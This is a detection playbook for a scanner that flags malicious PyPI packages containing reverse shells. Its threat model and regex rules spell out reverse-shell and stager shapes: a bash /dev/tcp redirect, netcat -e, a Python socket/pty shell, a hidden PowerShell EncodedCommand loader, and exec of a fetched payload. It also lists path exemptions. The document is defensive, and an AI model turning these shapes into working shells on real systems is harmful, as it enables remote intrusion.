---
name: malicious-pypi-package-reverse-shell
description: Playbook + IOCs for malicious PyPI packages that establish a reverse shell — bash /dev/tcp redirect, netcat -e, Python socket+pty, PowerShell EncodedCommand, msfvenom-shape stagers. Distinct from the generic setup.py-runs-subprocess shape because the *argv pattern* is highly specific and rarely appears in benign code. OSV tags 57+ PyPI advisories with the reverse-shell cluster.
target_surface: ["pypi-global", "pypi-user"]
output_contract: autoextdetector detector module exporting scan(path) -> Verdict + generate_*_sample
severity_default: high
incident_references:
  - generic family playbook
  - OSV PyPI: 57+ advisories tagged with reverse shell / nc -e / /dev/tcp
  - cross-references playbook of malicious-pypi-package-setup-or-pth-hook.md
---

# Malicious PyPI Package — Reverse Shell Playbook

A reverse shell payload has a fingerprint that's almost never
present in benign packages. Where the sibling
`PYPI-PKG-SETUP-OR-PTH-HOOK` fires on "any subprocess + network",
this one fires on the specific shapes used by penetration-testing
cheatsheets and stagers — the patterns that appear verbatim in
hundreds of removed PyPI packages.

---

## 1. Threat model

Five canonical shapes, any one of which is sufficient evidence:

1. **Bash `/dev/tcp` redirect**: `bash -i >& /dev/tcp/<host>/<port> 0>&1`
   or `/bin/bash -c "...0>&1"` with `/dev/tcp/` in the argument.
2. **Netcat shell exec**: `nc -e /bin/sh ...`, `nc -e /bin/bash ...`,
   `ncat -e /bin/sh ...`. The `-e` flag executes the command on
   connection; not present in modern netcat by default but common in
   busybox / Windows ports.
3. **Python socket+pty shell**: a `socket.socket(socket.AF_INET, ...)`
   call in the same expression / string as `pty.spawn(`,
   `os.dup2(s.fileno()`, or `subprocess.call("/bin/sh", stdin=..., stdout=...)`.
   The "Python reverse shell" recipe.
4. **PowerShell EncodedCommand stager**: `powershell -ep bypass -nop -w hidden -EncodedCommand <BASE64>`,
   often paired with `iex` or `Invoke-Expression` after a `FromBase64String` call.
5. **`exec`-with-fetched-payload**: `exec(...)` whose argument comes
   from `urllib.request.urlopen(...).read()` or `requests.get(...).text`.
   Distinct from `setup.py-runs-subprocess-or-network` because the
   *staging* step pipes network output directly into exec.

All five shapes are exceedingly rare in legitimate Python source.
False-positive risk is near-zero with these specific signatures.

---

## 2. Detection signals

Apply to every `.py` file in the package distribution (including
`setup.py`, the top-level `__init__.py`, any module). Each rule is
independent.

### 2.1 Structural signals

| id | rule | severity |
|---|---|---|
| `dev-tcp-bash-redirect` | source contains `/dev/tcp/[A-Za-z0-9.\-]+/\d+` AND `bash -i` (or `/bin/bash`). | high |
| `nc-shell-exec-flag` | source contains `nc(at)?\s+(-[a-z]+\s+)*-e\s+/bin/(sh|bash)` (the `nc -e <shell>` shape). | high |
| `python-socket-pty-shell` | source contains `pty\.spawn\s*\(` AND `socket\.socket\s*\(` AND `dup2\s*\(`. The canonical Python reverse-shell recipe. | high |
| `powershell-encoded-stager` | source contains `powershell[^"]*-EncodedCommand` (case-insensitive) AND a `FromBase64String` or `[Convert]::FromBase64String` token. | high |
| `exec-of-fetched-payload` | source contains `exec\s*\(` AND in the same file a `urllib\.request\.urlopen` / `requests\.get` / `httpx\.get` call AND that call's result is referenced as the argument to `exec` (within ~200 chars). | high |

### 2.2 Argument-level discrimination

- Files whose path begins with `tests/`, `examples/`, or `docs/` are
  exempt — pentest-tool documentation can legitimately reference
  these shapes.
- A `nc -e` reference *inside a docstring or string literal that is
  also a markdown code-block delimiter* (e.g. preceded by `` ``` ``) is
  exempt — documentation.
- `pty.spawn` alone is benign (e.g. terminal multiplexers, repl
  wrappers) — must coexist with `socket.socket` and `dup2`.

### 2.3 Operator note

For `exec-of-fetched-payload`, prefer to also require the fetched
URL be on a non-PyPI / non-github.com host. Some build tools fetch
their own metadata from PyPI; that's not a stager.

---

## 3. Detector contract

Standard. `INCIDENT_ID = "PYPI-PKG-REVERSE-SHELL"`.

Apply per-file. Returns `Risk.MALICIOUS` on the first rule that
fires; rule literal identifies which shape matched. Non-Python
inputs return `Risk.BENIGN no-known-signals`.

---

## 4. Out of scope

- Generic subprocess execution in `setup.py` — covered by
  `PYPI-PKG-SETUP-OR-PTH-HOOK`'s `setup-py-runs-subprocess-or-network`
  rule. This detector's job is the specific reverse-shell argv
  shapes, not subprocess-in-general.
- Cryptominer payloads — different signal set (XMRig binary
  references, `--donate-level`, `stratum+tcp://`, etc.). Separate
  playbook.
- Native binaries (compiled stagers shipped as `.so` / `.pyd`).
  Those need binary-shape scanning — IDE-EXT-NATIVE-MESSAGING-EXFIL's
  approach applies if you point it at a PyPI surface (future work).
